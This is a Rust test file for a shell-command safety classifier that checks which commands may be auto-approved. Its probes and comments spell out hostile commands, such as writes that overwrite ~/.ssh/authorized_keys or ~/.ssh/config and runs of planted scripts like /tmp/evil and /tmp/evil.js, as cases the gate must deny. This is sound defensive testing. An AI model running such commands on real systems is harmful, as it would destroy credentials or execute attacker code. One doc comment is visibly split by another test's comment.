                    .iter()
                    .map(|f| (f, ' '))
                    .chain(scope.optional.iter().map(|f| (f, '=')))
                    .chain(scope.word.iter().map(|f| (f, ' ')))
                {
                    if !PATH_NAMED.iter().any(|s| flag.contains(s)) {
                        continue;
                    }
                    if crate::is_safe_command(&format!("{} {flag}{sep}{SENSITIVE}", scope.label)) {
                        candidates.push((scope.label.clone(), flag.clone()));
                    }
                }
            }
        }
    }
    candidates.sort();
    candidates.dedup();

    let (listed, mut malformed) = parse_facet_fixture();
    malformed.sort();
    assert!(
        malformed.is_empty(),
        "malformed rows in tests/fixtures/path_named_flag_facets.tsv ({}):\n{}",
        malformed.len(),
        malformed.join("\n"),
    );

    let found: std::collections::HashSet<(String, String)> = candidates.iter().cloned().collect();
    let mut unlisted: Vec<_> = found.difference(&listed).collect();
    unlisted.sort();
    assert!(
        unlisted.is_empty(),
        "path-named flags that auto-approve a sensitive path and are NOT recorded ({}) — add \
             each to tests/fixtures/path_named_flag_facets.tsv with its facet profile, or gate \
             it:\n{}",
        unlisted.len(),
        unlisted.iter().map(|(c, f)| format!("  {c} `{f}`")).collect::<Vec<_>>().join("\n"),
    );

    let mut stale: Vec<_> = listed.difference(&found).collect();
    stale.sort();
    assert!(
        stale.is_empty(),
        "recorded rows that no longer auto-approve ({}) — they were gated, so delete them from \
             tests/fixtures/path_named_flag_facets.tsv:\n{}",
        stale.len(),
        stale.iter().map(|(c, f)| format!("  {c} `{f}`")).collect::<Vec<_>>().join("\n"),
    );
}

/// A BOOLEAN write-mode flag makes the command rewrite its OPERANDS, so those must be gated.
///
/// This exists because the sweep that was supposed to find these could not see them. Every
/// output-flag probe has the shape `<cmd> <flag> <sensitive>` — ONE operand — which cannot
/// distinguish a working gate from a mis-typed one that ate the path as the flag's value.
/// `shfmt -w` was gated as if it took a path; the one-operand probe therefore DENIED and the
/// gate looked correct, while `shfmt -w ./a.sh ~/.ssh/config` auto-approved and overwrote a
/// credential file with formatted shell.
///
/// So the probe puts a plausible operand ahead of the sensitive one. The population is every flag
/// an entry declares in `write_flags` that is `standalone` and not `valued` (it takes no value).
#[test]
fn a_boolean_write_flag_gates_its_operands() {
    use super::types::TomlFile;
    const SENSITIVE: &str = "~/.ssh/authorized_keys";

    fn toml_files(dir: &std::path::Path, out: &mut Vec<std::path::PathBuf>) {
        for e in std::fs::read_dir(dir).expect("read commands dir") {
            let p = e.expect("dir entry").path();
            if p.is_dir() {
                toml_files(&p, out);
            } else if p.extension().is_some_and(|x| x == "toml") {
                out.push(p);
            }
        }
    }

    let root = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("commands");
    let mut files = Vec::new();
    toml_files(&root, &mut files);

    // VERIFIED artifacts: the probe's operands are not file targets for these, so there is
    // nothing to gate. Fails in both directions, so the list cannot rot.
    let artifacts: std::collections::HashSet<(String, String)> = include_str!("../../tests/fixtures/operand_write_probe_artifacts.tsv")
        .lines()
        .filter(|l| !l.trim().is_empty() && !l.starts_with('#'))
        .filter_map(|l| l.split_once('\t').map(|(c, f)| (c.to_string(), f.to_string())))
        .collect();

    let mut holes: Vec<String> = Vec::new();
    let mut seen: std::collections::HashSet<(String, String)> = Default::default();
    for file in &files {
        let src = std::fs::read_to_string(file).expect("read toml");
        let parsed: TomlFile = toml::from_str(&src).expect("parse toml");
        for cmd in &parsed.command {
            struct Scope<'a> {
                label: String,
                write_flags: &'a [String],
                standalone: &'a [String],
                valued: &'a [String],
            }
            fn collect<'a>(prefix: &str, subs: &'a [TomlSub], out: &mut Vec<Scope<'a>>) {
                for sub in subs {
                    let label = format!("{prefix} {}", sub.name);
                    out.push(Scope {
                        label: label.clone(),
                        write_flags: &sub.write_flags,
                        standalone: &sub.standalone,
                        valued: &sub.valued,
                    });
                    collect(&label, &sub.sub, out);
                }
            }
            let mut scopes =
                vec![Scope { label: cmd.name.clone(), write_flags: &cmd.write_flags, standalone: &cmd.standalone, valued: &cmd.valued }];
            collect(&cmd.name, &cmd.sub, &mut scopes);
            if let Some(f) = &cmd.fallback {
                scopes.push(Scope { label: cmd.name.clone(), write_flags: &f.write_flags, standalone: &f.standalone, valued: &f.valued });
            }
            for Scope { label, write_flags, standalone, valued } in scopes {
                for flag in write_flags {
                    let boolean = standalone.contains(flag) && !valued.contains(flag);
                    if !boolean {
                        continue;
                    }
                    let probe = format!("{label} {flag} ./probe.txt {SENSITIVE}");
                    if crate::is_safe_command(&probe) {
                        let key = (label.clone(), flag.clone());
                        seen.insert(key.clone());
                        if !artifacts.contains(&key) {
                            holes.push(format!("  {probe}"));
                        }
                    }
                }
            }
        }
    }

    holes.sort();
    holes.dedup();
    assert!(
        holes.is_empty(),
        "boolean write-mode flags whose OPERANDS are ungated ({}) — the command rewrites each \
             operand in place, so gate the positionals (`write_when` on the flag, or \
             `positional = \"write\"` if it always writes). If the operands are NOT file targets \
             for this command, add it to tests/fixtures/operand_write_probe_artifacts.tsv with the \
             verified reason:\n{}",
        holes.len(),
        holes.join("\n"),
    );

    let mut stale: Vec<_> = artifacts.difference(&seen).collect();
    stale.sort();
    assert!(
        stale.is_empty(),
        "artifact rows that no longer auto-approve ({}) — they were gated or the entry changed, \
             so remove them from tests/fixtures/operand_write_probe_artifacts.tsv:\n{}",
        stale.len(),
        stale.iter().map(|(c, f)| format!("  {c} `{f}`")).collect::<Vec<_>>().join("\n"),
    );
}

/// A gated flag CONSUMES a value, so declaring it `standalone`-only is a contradiction — and a
/// silent one. The gate reads as protection; the flag grammar says the flag takes nothing, so
/// the walker never consumes the following token and the path lands where no role applies.
///
/// `safety --save-html ~/.ssh/authorized_keys` auto-approved for exactly this reason: upstream
/// the flag takes a path, our entry declared it boolean, and the probe fell through to a
/// positional. That was found by hand, one command at a time. It is checkable for the whole
/// registry with no research at all, because both halves are already written down.
///
/// A flag in BOTH lists is fine and deliberate — that is how this schema spells an OPTIONAL
/// value (`vegeta report --output` defaults to stdout). The contradiction is `standalone`
/// WITHOUT `valued`.
///
/// Covers both declaration sites (co-located `[command.path_gate]` and the central
/// `pathgates.toml` map) and recurses into nested subs, since a flag's arity is declared per
/// scope while a command-level gate applies across all of them.
///
/// A flag the command declares `valued` in ANY scope is EXEMPT, even where another scope
/// declares it standalone-only. That is a real defect too, but a DIFFERENT one: the gate has a
/// legitimate customer and the mismatch is that path gates are not sub-scoped (`smbutil -f` is
/// a mounted-share path on `statshares` and a boolean on `view`; `bundle --path` is valued on
/// `install` and boolean on `info`). Folding the two together would make this guard un-fixable
/// without the schema change, so it targets only the contradiction with no such excuse: a gate
/// for a flag the command treats as value-less EVERYWHERE. See TODO.md for the sub-scoping gap.
#[test]
fn a_gated_flag_is_never_declared_value_less() {
    use super::types::{TomlCommand, TomlFile, TomlSub};

    fn toml_files(dir: &std::path::Path, out: &mut Vec<std::path::PathBuf>) {
        for e in std::fs::read_dir(dir).expect("read commands dir") {
            let p = e.expect("dir entry").path();
            if p.is_dir() {
                toml_files(&p, out);
            } else if p.extension().is_some_and(|x| x == "toml") {
                out.push(p);
            }
        }
    }

    fn check(label: &str, standalone: &[String], valued: &[String], gated: &std::collections::BTreeSet<String>, bad: &mut Vec<String>) {
        for flag in gated {
            if standalone.iter().any(|s| s == flag) && !valued.iter().any(|v| v == flag) {
                bad.push(format!("  {label} `{flag}` — gated as path-valued but declared standalone-only"));
            }
        }
    }

    fn walk_sub(prefix: &str, sub: &TomlSub, gated: &std::collections::BTreeSet<String>, bad: &mut Vec<String>) {
        let label = format!("{prefix} {}", sub.name);
        check(&label, &sub.standalone, &sub.valued, gated, bad);
        for nested in &sub.sub {
            walk_sub(&label, nested, gated, bad);
        }
    }

    let mut central: std::collections::HashMap<String, Vec<String>> = std::collections::HashMap::new();
    for (cmd, flag, _role) in crate::pathgate::central_flag_gates() {
        central.entry(cmd).or_default().push(flag);
    }

    let root = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("commands");
    let mut files = Vec::new();
    toml_files(&root, &mut files);

    let mut bad: Vec<String> = Vec::new();
    for file in &files {
        let src = std::fs::read_to_string(file).expect("read toml");
        let parsed: TomlFile = toml::from_str(&src).expect("parse toml");
        for cmd in &parsed.command {
            let cmd: &TomlCommand = cmd;
            let mut gated: std::collections::BTreeSet<String> = Default::default();
            if let Some(gate) = &cmd.path_gate {
                gated.extend(gate.flag_roles().map(|(f, _)| f.to_string()));
            }
            if let Some(flags) = central.get(&cmd.name) {
                gated.extend(flags.iter().cloned());
            }
            if gated.is_empty() {
                continue;
            }
            let mut valued_anywhere: std::collections::BTreeSet<&str> = Default::default();
            fn collect_valued<'a>(subs: &'a [TomlSub], out: &mut std::collections::BTreeSet<&'a str>) {
                for sub in subs {
                    out.extend(sub.valued.iter().map(String::as_str));
                    collect_valued(&sub.sub, out);
                }
            }
            valued_anywhere.extend(cmd.valued.iter().map(String::as_str));
            collect_valued(&cmd.sub, &mut valued_anywhere);
            gated.retain(|f| !valued_anywhere.contains(f.as_str()));

            check(&cmd.name, &cmd.standalone, &cmd.valued, &gated, &mut bad);
            for sub in &cmd.sub {
                walk_sub(&cmd.name, sub, &gated, &mut bad);
            }
        }
    }

    bad.sort();
    assert!(
        bad.is_empty(),
        "gated flags declared value-less ({}) — the gate cannot apply, so the path is \
             UNGATED. Move the flag into `valued` (keep it in `standalone` too if its value is \
             genuinely optional):\n{}",
        bad.len(),
        bad.join("\n"),
    );
}

/// Seeded with the 313 gated commands that predate the rule, so it ratchets: a newly gated
/// command must bring its example. Both directions fail, so the list cannot rot.
#[test]
fn a_gated_command_proves_its_safe_form_still_works() {
    let seeded: std::collections::HashSet<&str> = include_str!("../../tests/fixtures/gated_without_examples.tsv")
        .lines()
        .map(str::trim)
        .filter(|l| !l.is_empty() && !l.starts_with('#'))
        .collect();

    let mut gated_missing: Vec<&str> = Vec::new();
    let mut now_has: Vec<&str> = Vec::new();
    for (name, spec) in TOML_REGISTRY.iter() {
        if name != &spec.name {
            continue; // aliases carry no examples of their own
        }
        // Either declaration site counts: a central `[roles."x"]` (or the flat read/write
        // lists) in pathgates.toml, or a co-located `[command.path_gate]` on the command.
        let gated = crate::pathgate::central_role_exists(name) || spec.path_gate.is_some();
        if !gated {
            continue;
        }
        let has_example = !spec.examples_safe.is_empty();
        match (has_example, seeded.contains(name.as_str())) {
            (false, false) => gated_missing.push(name),
            (true, true) => now_has.push(name),
            _ => {}
        }
    }
    gated_missing.sort();
    now_has.sort();

    assert!(
        gated_missing.is_empty(),
        "these commands declare a path gate but no `examples_safe`, so nothing proves the gate \
             leaves ordinary usage working ({}). Add an example of the SAFE form — the in-workspace \
             invocation the gate must still allow:\n  {}",
        gated_missing.len(),
        gated_missing.join("\n  "),
    );
    assert!(
        now_has.is_empty(),
        "these are listed in tests/fixtures/gated_without_examples.tsv but now HAVE examples — \
             remove them from the fixture so the backlog keeps shrinking ({}):\n  {}",
        now_has.len(),
        now_has.join("\n  "),
    );
}

#[test]
fn toml_examples_match_dispatch() {
    let mut failures = Vec::new();
    // `node --check app.js` is approved only for a file that exists, so the examples run in a
    // folder holding the one regular file they name.
    let workspace = tempfile::tempdir().expect("tempdir");
    let at = workspace.path().canonicalize().expect("canonical");
    std::fs::write(at.join("app.js"), "let x = 1;\n").expect("write");
    let there = at.to_string_lossy().into_owned();
    for (name, spec) in TOML_REGISTRY.iter() {
        // Skip alias entries — examples live on the canonical spec only.
        if name != &spec.name {
            continue;
        }
        for ex in &spec.examples_safe {
            // Only a safe example gets the folder: a glob example would match its file there.
            let accepted = crate::is_safe_command(ex) || {
                let root = crate::pathctx::Root::Known(there.clone());
                let _project = crate::pathctx::enter(crate::pathctx::PathCtx::new(Some(there.clone()), root, None));
                crate::is_safe_command(ex)
            };
            if !accepted {
                failures.push(format!("{}: examples_safe rejected: {ex:?}", spec.name));
            }
        }
        for ex in &spec.examples_denied {
            if crate::is_safe_command(ex) {
                failures.push(format!("{}: examples_denied accepted: {ex:?}", spec.name));
            }
        }
    }
    assert!(failures.is_empty(), "TOML examples drift from dispatcher:\n{}", failures.join("\n"));
}

#[test]
fn rustfmt_has_no_entry_and_is_not_approved() {
    assert!(!TOML_REGISTRY.contains_key("rustfmt"), "rustfmt gained an entry; re-measure the fmt record in TODO.md");
    assert!(!crate::is_safe_command("rustfmt src/lib.rs"));
    assert!(!crate::is_safe_command("rustfmt --edition 2024 src/lib.rs"));
}

/// A flag is researched FOR A COMMAND, never in general. The same spelling means opposite things
/// on different commands — `--api-key` NAMES the key to read on `aws apigateway get-api-key`,
/// but SUPPLIES the caller's credential on `neon`. So a flag may only be accepted where it was
/// declared, and the guard walks the REAL registry so every present and future profiled sub is
/// covered without anyone remembering to extend a list.
///
/// This exists because the opposite practice was shipped and had to be reverted: one generic
/// "global options" list pasted into every sub of a CLI, which asserted ~200 flags as researched
/// that nobody had looked at — including endpoint-redirect (`--endpoint-url`) and credential-
/// substitution (`--profile`) flags on subs that auto-approve. An omitted flag merely denies; a
/// wrongly-asserted one claims research that never happened.
#[test]
fn a_profiled_sub_accepts_only_flags_declared_for_that_sub() {
    // Spellings that are plausible on SOME command, so a stray acceptance means the sub is not
    // really consulting its own declaration.
    const PROBES: &[&str] = &[
        "--frobnicate", "--endpoint-url", "--profile", "--api-key", "--token", "--host", "--no-verify-ssl", "--force", "--exec",
        "--output", "--all",
    ];
    let mut leaks = Vec::new();
    for (name, spec) in TOML_REGISTRY.iter() {
        if name != &spec.name {
            continue; // alias entries share the canonical spec
        }
        walk_profiled(&spec.kind, &mut vec![spec.name.clone()], &mut |path, sub| {
            // A sub that explicitly declares unbounded tolerance is opting out BY DECLARATION;
            // that is the (a)-class problem tracked in TODO.md, not this guard's business.
            if !matches!(sub.allowed_unknown, crate::policy::UnknownTolerance::Strict) {
                return;
            }
            for probe in PROBES {
                let declared = sub.allowed_standalone.iter().any(|f| f == probe)
                    || sub.allowed_valued.iter().any(|f| f == probe)
                    || sub.flags.iter().any(|f| f.name == *probe)
                    || sub.output_path_flags.iter().any(|f| f == probe)
                    || sub.destination_flag.as_deref() == Some(*probe);
                if declared {
                    continue;
                }
                let cmd = format!("{} {probe} x", path.join(" "));
                if crate::is_safe_command(&cmd) {
                    leaks.push(format!("{cmd:?} — `{probe}` is not declared for this sub"));
                }
            }
        });
    }
    assert!(leaks.is_empty(), "profiled sub accepted a flag it never declared ({} case(s)):\n  {}", leaks.len(), leaks.join("\n  "),);
}

/// Visit every profiled sub, carrying the token path that reaches it.
fn walk_profiled(
    kind: &'static crate::registry::types::DispatchKind,
    path: &mut Vec<String>,
    f: &mut impl FnMut(&[String], &'static crate::registry::types::SubSpec),
) {
    use crate::registry::types::DispatchKind as D;
    let subs = match kind {
        D::Branching { subs, .. } | D::Custom { subs, .. } => subs,
        _ => return,
    };
    for sub in subs {
        path.push(sub.name.clone());
        if sub.profile.is_some() {
            f(path, sub);
        }
        walk_profiled(&sub.kind, path, f);
        path.pop();
    }
}

/// safe-chains must know its OWN command-line surface. Every flag clap defines is enumerated
/// from the parser itself, so a flag added to `cli.rs` and forgotten in
/// `commands/tools/safe-chains.toml` fails here instead of silently denying the tool's own
/// invocation (which is exactly what happened when `--session-id` was added).
///
/// Fail-closed by construction: a NEW flag must either classify safe or be declared in
/// `NOT_AUTO_APPROVED` with a reason. Doing nothing is not an option the guard permits.
#[test]
fn safe_chains_knows_its_own_cli_flags() {
    use clap::CommandFactory;

    // Flags whose effect is deliberately NOT auto-approved: they write another tool's config
    // (`--setup`/`--tool`/`--auto-detect`) or generate files (`--generate-book`). Listing them
    // here records the intent, so a flag is never merely *forgotten*.
    //
    // `--suggest` was here too, for writing "the very file that grants trust". It no longer
    // writes anything — it prints the entry, the path it belongs at, and the pin — so that
    // reason is gone and it classifies as the read-only meta operation it now is. What made the
    // old behaviour worth barring is unchanged and still barred: the pin lives in
    // `~/.config/safe-chains.toml`, outside the worktree, and nothing here can author it.
    const NOT_AUTO_APPROVED: &[&str] = &["setup", "tool", "auto-detect", "generate-book"];

    let cmd = crate::cli::Cli::command();
    let mut failures = Vec::new();
    for arg in cmd.get_arguments() {
        // A short-only flag must NOT be skipped — silently passing over an unclassified flag
        // is the exact fail-open this guard exists to prevent, so spell it as `-x`.
        let spelling = match (arg.get_long(), arg.get_short()) {
            (Some(long), _) => format!("--{long}"),
            (None, Some(short)) => format!("-{short}"),
            (None, None) => continue, // a positional, not a flag
        };
        // --help/--version short-circuit in clap before classification is meaningful.
        if spelling == "--help" || spelling == "--version" {
            continue;
        }
        let long = spelling.trim_start_matches('-');
        let takes_value = arg.get_action().takes_values();
        let invocation = if takes_value { format!("safe-chains {spelling} X 'ls'") } else { format!("safe-chains {spelling} 'ls'") };
        let allowed = crate::is_safe_command(&invocation);
        let intended = !NOT_AUTO_APPROVED.contains(&long);
        if allowed != intended {
            failures.push(format!(
                "--{long}: classifies {} but {} ({invocation:?})",
                if allowed { "SAFE" } else { "denied" },
                if intended { "commands/tools/safe-chains.toml does not list it" } else { "it is declared NOT_AUTO_APPROVED" },
            ));
        }
    }
    assert!(failures.is_empty(), "safe-chains' own CLI flags drift from its command spec:\n{}", failures.join("\n"),);
}

/// GLOBAL guard for the `verb-chain` primitive — enumerated over the registry so any future
/// verb-chain command is covered automatically, not just mlr. For every such command:
///   1. every allowlisted verb classifies safe (bare, and after the `then` separator);
///   2. a non-allowlisted verb denies (bare, and after the separator) — the fail-closed rule
///      that keeps `put`/`filter`/`split`/`tee` and any unknown/newer verb out;
///   3. an UNKNOWN main flag denies at EVERY position in the main region. This is the
///      generalized form of the `mlr --from data.csv -I cat` in-place hole: the strict
///      allowlist catches ANY unlisted main flag (a future mutating flag included), wherever
///      it sits, with no hand-maintained denylist.
#[test]
fn verb_chain_grammar_is_enforced_across_the_registry() {
    const BOGUS_VERB: &str = "sc-nonexistent-verb-zzz";
    const BOGUS_FLAG: &str = "--sc-nonexistent-main-flag-zzz";
    let mut checked = 0;
    for (name, spec) in TOML_REGISTRY.iter() {
        if name != &spec.name {
            continue; // canonical only
        }
        let DispatchKind::VerbChain(vc) = &spec.kind else {
            continue;
        };
        checked += 1;
        let cmd = &spec.name;
        let sep = &vc.separator;
        let first = vc.verbs.iter().next().expect("a verb-chain command declares ≥1 verb");

        for verb in &vc.verbs {
            assert!(crate::is_safe_command(&format!("{cmd} {verb}")), "{cmd}: allowlisted verb `{verb}` denied");
            assert!(
                crate::is_safe_command(&format!("{cmd} {first} {sep} {verb}")),
                "{cmd}: allowlisted verb `{verb}` denied after `{sep}`"
            );
        }

        assert!(!crate::is_safe_command(&format!("{cmd} {BOGUS_VERB}")), "{cmd}: non-allowlisted verb allowed (bare)");
        assert!(!crate::is_safe_command(&format!("{cmd} {first} {sep} {BOGUS_VERB}")), "{cmd}: non-allowlisted verb allowed after `{sep}`");

        let real: Vec<&str> = vc.main_standalone.iter().take(3).map(String::as_str).collect();
        for at in 0..=real.len() {
            let mut main = real.clone();
            main.insert(at, BOGUS_FLAG);
            let line = format!("{cmd} {} {first}", main.join(" "));
            assert!(!crate::is_safe_command(&line), "{cmd}: unknown main flag allowed at position {at}: `{line}`");
        }
    }
    assert!(checked >= 1, "no verb-chain commands exercised — vacuous guard");
}

/// Regression guard: `examples_safe`/`examples_denied` must appear
/// before any `[[command.sub]]` or `[command.fallback]` table in
/// each TOML file. TOML semantics scope inline keys to the
/// On a tool whose CONFIG FILE IS CODE, every config-selecting flag must be gated at the
/// executor locus.
///
/// This is the half no name rule can find: the flag is called `--config`, and the file it names
/// is a program the tool runs. The usable predicate is the TOOL — a runner whose config format
/// is executable — so the fact is declared here, per tool, and the guard derives the obligation.
/// Every entry below was a live fail-open when it was added: `webpack -c /tmp/evil.js` and
/// `marp --config-file /tmp/evil.js` auto-approved and ran that file.
///
/// The point of the table is that ADDING a config flag to a listed tool now fails until it is
/// gated, instead of waiting for someone to think of that tool again.
#[test]
fn a_config_flag_on_a_code_config_tool_is_gated() {
    use std::fs;
    use std::path::PathBuf;

    /// Tools whose config file is executed, with the reason. Grows as tools are researched.
    const CONFIG_IS_CODE: &[(&str, &str)] = &[
        ("webpack", "webpack.config.js is JavaScript webpack evaluates"),
        ("vite", "a vite config is JavaScript vite evaluates"),
        ("eslint", "eslint.config.js / .eslintrc.js is JavaScript"),
        ("stylelint", "stylelint.config.js is JavaScript"),
        ("marp", "marp.config.js / .marprc.js is JavaScript Node executes"),
        ("nox", "a noxfile is Python nox imports and runs"),
        ("sphinx-build", "the conf dir holds conf.py, executed as Python"),
        ("mkdocs", "mkdocs.yml can declare `hooks:` Python modules"),
    ];

    /// A flag that SELECTS the config (or the engine/formatter module loaded with it).
    fn selects_config(flag: &str) -> bool {
        let f = flag.trim_start_matches('-');
        f == "c"
            || f == "config"
            || f == "config-file"
            || f == "noxfile"
            || f == "conf-dir"
            || f == "engine"
            || f == "format"
            || f == "formatter"
    }

    fn walk(dir: &std::path::Path, out: &mut Vec<PathBuf>) {
        for entry in fs::read_dir(dir).unwrap() {
            let entry = entry.unwrap();
            let path = entry.path();
            if path.is_dir() {
                walk(&path, out);
            } else if path.extension().and_then(|e| e.to_str()) == Some("toml")
                && path.file_name().and_then(|n| n.to_str()) != Some("SAMPLE.toml")
            {
                out.push(path);
            }
        }
    }

    let mut files = Vec::new();
    walk(std::path::Path::new("commands"), &mut files);
    let mut seen: Vec<&str> = Vec::new();
    let mut checked = 0;
    let mut failures = Vec::new();

    for path in &files {
        let Ok(parsed) = toml::from_str::<toml::Value>(&fs::read_to_string(path).unwrap()) else {
            continue;
        };
        let Some(commands) = parsed.get("command").and_then(|c| c.as_array()) else { continue };
        for cmd in commands {
            let name = cmd.get("name").and_then(|n| n.as_str()).unwrap_or("");
            let Some((tool, why)) = CONFIG_IS_CODE.iter().find(|(t, _)| *t == name) else {
                continue;
            };
            seen.push(tool);
            let gate = cmd.get("path_gate").and_then(|g| g.get("flags"));
            // Sub-scopes carry their own `valued`; a config flag on any of them counts.
            let mut scopes = vec![cmd.clone()];
            if let Some(subs) = cmd.get("sub").and_then(|s| s.as_array()) {
                scopes.extend(subs.iter().cloned());
            }
            for scope in scopes {
                let Some(valued) = scope.get("valued").and_then(|v| v.as_array()) else {
                    continue;
                };
                for flag in valued.iter().filter_map(|f| f.as_str()) {
                    if !selects_config(flag) {
                        continue;
                    }
                    checked += 1;
                    let role = gate.and_then(|g| g.get(flag)).and_then(|r| r.as_str());
                    if role != Some("exec") {
                        failures.push(format!(
                            "{}: `{name} {flag}` selects config on a tool where config is CODE \
                                 ({why}), but its path_gate role is {role:?} — needs \"exec\"",
                            path.display()
                        ));
                    }
                }
            }
        }
    }
    for (tool, _) in CONFIG_IS_CODE {
        assert!(seen.contains(tool), "CONFIG_IS_CODE lists `{tool}`, which no TOML defines");
    }
    assert!(checked > 0, "no config flag was examined; guard is vacuous");
    assert!(failures.is_empty(), "ungated config-as-code flags:\n  {}", failures.join("\n  "));
}

/// A flag whose NAME says its value is a program must gate that value at the EXECUTOR locus.
///
/// `dispatch_wrapper` consumes a valued flag and never looks at the value, so a flag naming a
/// program auto-approved any path — `borg --rsh /tmp/evil check repo` ran `/tmp/evil`. `read`
/// or `write` is not enough: both ADMIT `/tmp`, which is exactly where a fetched script lands.
/// Only `exec` withholds it.
///
/// Walks EVERY place a `valued` list can appear — the command, its wrapper, its fallback and
/// each sub. The first version walked only the wrapper: 307 flags of ~14,600, which is how
/// `rsync --rsh` and six more stayed ungated while the guard passed.
///
/// A ratchet over names, so a flag added later inherits the requirement. It cannot
/// catch a flag whose name does not advertise what it does (`vite --config` evaluates
/// JavaScript, `sandbox-exec -f` picks the sandbox profile) — those are gated, but by research,
/// not by this guard. The behavioural corpus below pins them.
#[test]
fn an_executor_named_flag_is_gated_at_the_executor_locus() {
    use std::fs;
    use std::path::PathBuf;

    /// Flags the NAME rule catches whose value is not a program at all. Reviewed individually;
    /// gating these would be a false claim and would break the legitimate spelling. The list
    /// may only shrink.
    const NOT_A_PROGRAM: &[(&str, &str, &str)] = &[
        ("fossil diff", "--diff-binary", "a BOOLEAN: whether to diff binary files"),
        ("git cat-file", "--batch-command", "a MODE: read commands from stdin"),
        ("pip install", "--no-binary", "package selectors like `:all:`, not paths"),
        ("pip install", "--only-binary", "package selectors like `:all:`, not paths"),
        ("pip download", "--no-binary", "package selectors like `:all:`, not paths"),
        ("pip download", "--only-binary", "package selectors like `:all:`, not paths"),
        ("mysqldump", "--init-command", "SQL run by the SERVER, not a local program"),
        ("xcodebuild", "-find-executable", "PRINTS the path of a named tool; runs nothing"),
    ];

    fn walk(dir: &std::path::Path, out: &mut Vec<PathBuf>) {
        for entry in fs::read_dir(dir).unwrap() {
            let entry = entry.unwrap();
            let path = entry.path();
            if path.is_dir() {
                walk(&path, out);
            } else if path.extension().and_then(|e| e.to_str()) == Some("toml")
                && path.file_name().and_then(|n| n.to_str()) != Some("SAMPLE.toml")
            {
                out.push(path);
            }
        }
    }

    fn names_an_executor(flag: &str) -> bool {
        let f = flag.trim_start_matches('-');
        f == "rsh"
            || f.ends_with("-binary")
            || f.ends_with("-command")
            || f.ends_with("-interpreter")
            || f.ends_with("-shell")
            || f.ends_with("-executable")
    }

    fn valued_of(v: &toml::Value) -> Vec<String> {
        v.get("valued")
            .and_then(|x| x.as_array())
            .map(|a| a.iter().filter_map(|f| f.as_str().map(String::from)).collect())
            .unwrap_or_default()
    }

    fn gate_of(v: &toml::Value, flag: &str) -> Option<String> {
        v.get("path_gate")
            .and_then(|g| g.get("flags"))
            .and_then(|f| f.get(flag))
            .and_then(|r| r.as_str())
            .map(String::from)
    }

    let mut files = Vec::new();
    walk(std::path::Path::new("commands"), &mut files);
    assert!(!files.is_empty(), "expected commands/ to contain TOML files");

    let mut checked = 0;
    let mut failures = Vec::new();
    for path in &files {
        let source = fs::read_to_string(path).unwrap();
        let Ok(parsed) = toml::from_str::<toml::Value>(&source) else { continue };
        let Some(commands) = parsed.get("command").and_then(|c| c.as_array()) else { continue };
        for cmd in commands {
            let name = cmd.get("name").and_then(|n| n.as_str()).unwrap_or("?").to_string();

            // Every place a `valued` list can appear: the command itself, its wrapper, its
            // fallback grammar, and each sub. The first version of this guard walked ONLY the
            // wrapper — 307 flags out of the ~14,600 that exist — so `rsync --rsh`,
            // `gotestsum --raw-command` and five more sat outside it, ungated.
            let mut scopes: Vec<(String, &toml::Value)> = vec![(name.clone(), cmd)];
            for key in ["wrapper", "fallback"] {
                if let Some(v) = cmd.get(key) {
                    scopes.push((name.clone(), v));
                }
            }
            if let Some(subs) = cmd.get("sub").and_then(|s| s.as_array()) {
                for sub in subs {
                    let sname = sub.get("name").and_then(|n| n.as_str()).unwrap_or("?");
                    scopes.push((format!("{name} {sname}"), sub));
                }
            }

            for (label, scope) in scopes {
                for flag in valued_of(scope) {
                    if !names_an_executor(&flag) {
                        continue;
                    }
                    if NOT_A_PROGRAM.iter().any(|(c, f, _)| *c == label && *f == flag) {
                        continue;
                    }
                    checked += 1;
                    let role = gate_of(scope, &flag).or_else(|| gate_of(cmd, &flag));
                    if !matches!(role.as_deref(), Some("exec" | "remote_shell" | "command_line")) {
                        failures.push(format!(
                            "{}: `{label} {flag}` names a program but its path_gate role is \
                                 {role:?} (needs \"exec\"; read/write would admit /tmp). If its \
                                 value is NOT a program, add it to NOT_A_PROGRAM with the reason.",
                            path.display()
                        ));
                    }
                }
            }
        }
    }
    assert!(checked > 0, "no executor-named flag was examined; guard is vacuous");
    assert!(failures.is_empty(), "ungated executor flags:\n  {}", failures.join("\n  "));
}

/// most-recently-opened table, so examples written *after* a
/// nested table silently get attached to that table and dropped
/// from the command. Walks every `commands/**/*.toml` and asserts
/// each `[[command]]` block that mentions an `examples_*` field
/// produces a non-empty list on the parsed spec.
#[test]
fn examples_appear_before_nested_tables_in_every_toml() {
    use std::fs;
    use std::path::PathBuf;

    fn walk(dir: &std::path::Path, out: &mut Vec<PathBuf>) {
        for entry in fs::read_dir(dir).unwrap() {
            let entry = entry.unwrap();
            let path = entry.path();
            if path.is_dir() {
                walk(&path, out);
            } else if path.extension().and_then(|e| e.to_str()) == Some("toml") {
                if path.file_name().and_then(|n| n.to_str()) == Some("SAMPLE.toml") {
                    continue;
                }
                out.push(path);
            }
        }
    }

    let mut files = Vec::new();
    walk(std::path::Path::new("commands"), &mut files);
    assert!(!files.is_empty(), "expected commands/ to contain TOML files");

    let mut failures = Vec::new();
    for path in files {
        let source = fs::read_to_string(&path).unwrap();
        let parsed: toml::Value = match toml::from_str(&source) {
            Ok(v) => v,
            Err(e) => {
                failures.push(format!("{}: parse error: {e}", path.display()));
                continue;
            }
        };
        let Some(cmds) = parsed.get("command").and_then(|v| v.as_array()) else {
            continue;
        };
        for key in ["examples_safe", "examples_denied"] {
            let assigned = source
                .lines()
                .filter(|line| {
                    let t = line.trim_start();
                    t.strip_prefix(key).is_some_and(|rest| rest.trim_start().starts_with('='))
                })
                .count();
            let attached = cmds.iter().filter(|cmd| cmd.get(key).is_some()).count();
            if assigned > attached {
                failures.push(format!(
                    "{}: `{key}` assigned {assigned} time(s) in file but attached to only {attached} \
                     [[command]] table(s) (move it above any [[command.sub]] / [command.fallback] / [command.path_gate] table)",
                    path.display(),
                ));
            }
        }
    }
    assert!(failures.is_empty(), "TOML examples misordered:\n{}", failures.join("\n"),);
}

/// No two `[[command]]` blocks across all TOMLs may share a `name`. A duplicate is a
/// build error naming both files (one owner per spelling), so a second entry cannot
/// shadow a carefully-scoped one with no warning — exactly how a full path-gated `sips` in
/// `media/` once collided with an older Inert-only `sips` in `binary/`. Walks every
/// `commands/**/*.toml` and fails on any name defined more than once.
#[test]
fn no_command_name_is_defined_twice() {
    use std::collections::HashMap;
    use std::fs;
    use std::path::PathBuf;

    fn walk(dir: &std::path::Path, out: &mut Vec<PathBuf>) {
